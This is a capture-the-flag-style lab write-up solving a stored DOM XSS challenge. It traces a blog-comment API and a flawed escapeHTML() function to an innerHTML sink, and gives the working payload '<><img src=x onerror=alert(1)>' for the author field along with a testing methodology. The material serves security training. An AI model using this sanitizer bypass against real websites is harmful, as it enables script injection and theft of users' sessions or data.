## Lab Information

- **Type:** Stored DOM-based XSS
    
- **Location:** Blog comment functionality
    
- **Source:** Stored comment data from `/post/comment?postId=...`
    
- **Vulnerable JavaScript:** `/resources/js/loadCommentsWithVulnerableEscapeHtml.js`
    
- **Sink:** `innerHTML`
    
- **Goal:** Execute `alert(1)`
    

---

## 1. Lab Description

This lab contains a **Stored DOM XSS** vulnerability in the blog comment functionality.

The malicious input is stored as part of a comment and later retrieved through the comments API.

Client-side JavaScript processes the stored data and inserts it into the DOM using `innerHTML`.

The vulnerable flow is:

```text
Comment Input
     ↓
Stored on Server
     ↓
/post/comment?postId=1
     ↓
JSON Response
     ↓
displayComments()
     ↓
escapeHTML()
     ↓
innerHTML
     ↓
XSS
```

---

## 2. Finding the Comments API

The page loads:

```html
<script src="/resources/js/loadCommentsWithVulnerableEscapeHtml.js">
```

The JavaScript retrieves comments using:

```http
GET /post/comment?postId=1
```

Example response:

```json
{
  "avatar":"",
  "website":"",
  "date":"2026-07-18T02:31:12.616Z",
  "body":"It was an illuminating blog and by which I mean it illuminated my phone screen during a power cut. Thanks.",
  "author":"Billy Thackid"
}
```

This confirms that comment data is returned as JSON and later processed by client-side JavaScript.

---

## 3. Analyze `escapeHTML()`

The vulnerable JavaScript contains:

```javascript
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```

At first glance this looks like HTML escaping, but it is incomplete.

It only replaces the **first occurrence** of:

```text
<
>
```

It does not properly sanitize all HTML-sensitive characters or all occurrences.

---

## 4. Analyze the Author Flow

The important part of the code is:

```javascript
if (comment.author) {
    if (comment.website) {
        let websiteElement = document.createElement("a");
        websiteElement.setAttribute("id", "author");
        websiteElement.setAttribute("href", comment.website);
        firstPElement.appendChild(websiteElement)
    }

    let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
    firstPElement.innerHTML = newInnerHtml
}
```

The important operation is:

```javascript
firstPElement.innerHTML = newInnerHtml
```

This causes the browser to parse the resulting string as HTML.

---

## 5. Initial Investigation

I initially investigated the `website` field.

For example, I tested a value similar to:

```text
http:example.com"javascript:alert(1)
```

The resulting DOM showed:

```html
<a id="author" href="http:example.com&quot;javascript:alert(1)"></a>
```

This showed that the quote was not escaping the `href` attribute.

Therefore, the `website` payload was not the correct exploitation path.

---

## 6. Focus on the Author Field

The `author` value is passed through:

```javascript
escapeHTML(comment.author)
```

However, the function only replaces the first `<` and `>`.

For example:

```text
<><img src=x onerror=alert(1)>
```

contains multiple HTML-sensitive characters.

Because only the first `<` and `>` are replaced, the remaining HTML can survive the incomplete escaping.

The processed value is eventually assigned to:

```javascript
firstPElement.innerHTML = newInnerHtml;
```

The browser therefore interprets the remaining HTML as actual markup.

---

## 7. Successful Payload

The payload used in the **author name** was:

```html
<><img src=x onerror=alert(1)>
```

The comment was submitted with this value as the author.

When the stored comment was later loaded and processed by:

```javascript
firstPElement.innerHTML = newInnerHtml
```

the remaining `<img>` element was interpreted as HTML.

The invalid image source triggered:

```html
onerror=alert(1)
```

and the alert executed.

---

## 8. Why the Payload Works

The vulnerable escaping function is:

```javascript
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```

Given:

```html
<><img src=x onerror=alert(1)>
```

there are multiple `<` characters.

The first `<` is escaped, but subsequent HTML markup is not completely escaped.

Conceptually:

```text
Input
 ↓
<><img src=x onerror=alert(1)>
 ↓
Incomplete escaping
 ↓
Remaining <img> markup
 ↓
innerHTML
 ↓
Browser parses HTML
 ↓
<img src=x onerror=alert(1)>
 ↓
Image error
 ↓
alert(1)
```

---

## 9. Full Exploitation Flow

```text
Attacker
   ↓
Submit malicious author name
   ↓
Comment stored by application
   ↓
GET /post/comment?postId=1
   ↓
JSON contains malicious author
   ↓
JSON.parse()
   ↓
displayComments(comments)
   ↓
escapeHTML(comment.author)
   ↓
firstPElement.innerHTML = newInnerHtml
   ↓
Browser parses remaining HTML
   ↓
<img src=x onerror=alert(1)>
   ↓
alert(1)
```

---

## 10. Important Findings

### Stored

The payload is stored in the comment.

```text
Comment
  ↓
Database
  ↓
Comments API
```

### DOM-based

The final execution happens in the browser through JavaScript:

```javascript
firstPElement.innerHTML = newInnerHtml;
```

### Vulnerable sanitizer

```javascript
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```

The escaping is incomplete.

### Dangerous sink

```javascript
innerHTML
```

---

## 11. Key Takeaway

Do not assume that a function named `escapeHTML()` is actually secure.

Always inspect exactly what it does.

In this lab:

```text
escapeHTML()
     ↓
only first < and > replaced
     ↓
remaining markup survives
     ↓
innerHTML
     ↓
HTML parsing
     ↓
JavaScript execution
```

The final successful payload was:

```html
<><img src=x onerror=alert(1)>
```

and it was injected into the **author name** field.

---

## 12. Testing Methodology

When testing Stored DOM XSS:

1. Identify where the data is stored.
    
2. Find the API that retrieves the stored data.
    
3. Locate the JavaScript that processes the response.
    
4. Trace each user-controlled field.
    
5. Look for sanitization/encoding functions.
    
6. Inspect the exact implementation of the sanitizer.
    
7. Identify dangerous DOM sinks such as:
    
    - `innerHTML`
        
    - `outerHTML`
        
    - `insertAdjacentHTML()`
        
    - `document.write()`
        
8. Determine whether the sanitized value can still become HTML.
    
9. Test with a harmless marker first.
    
10. Construct the XSS payload based on the exact context.
    

---

## Final Summary

|Component|Finding|
|---|---|
|Vulnerability|Stored DOM XSS|
|Functionality|Blog comments|
|Stored input|`author`|
|API|`/post/comment?postId=1`|
|Client-side function|`displayComments()`|
|Sanitizer|`escapeHTML()`|
|Sanitizer weakness|Only replaces first `<` and `>`|
|Sink|`innerHTML`|
|Successful payload|`<><img src=x onerror=alert(1)>`|
|Result|`alert(1)` executed|

### Core Lesson

> **Always analyze the complete data flow: stored input → API → JavaScript processing → sanitizer → DOM sink. A custom escaping function is only as secure as its actual implementation.**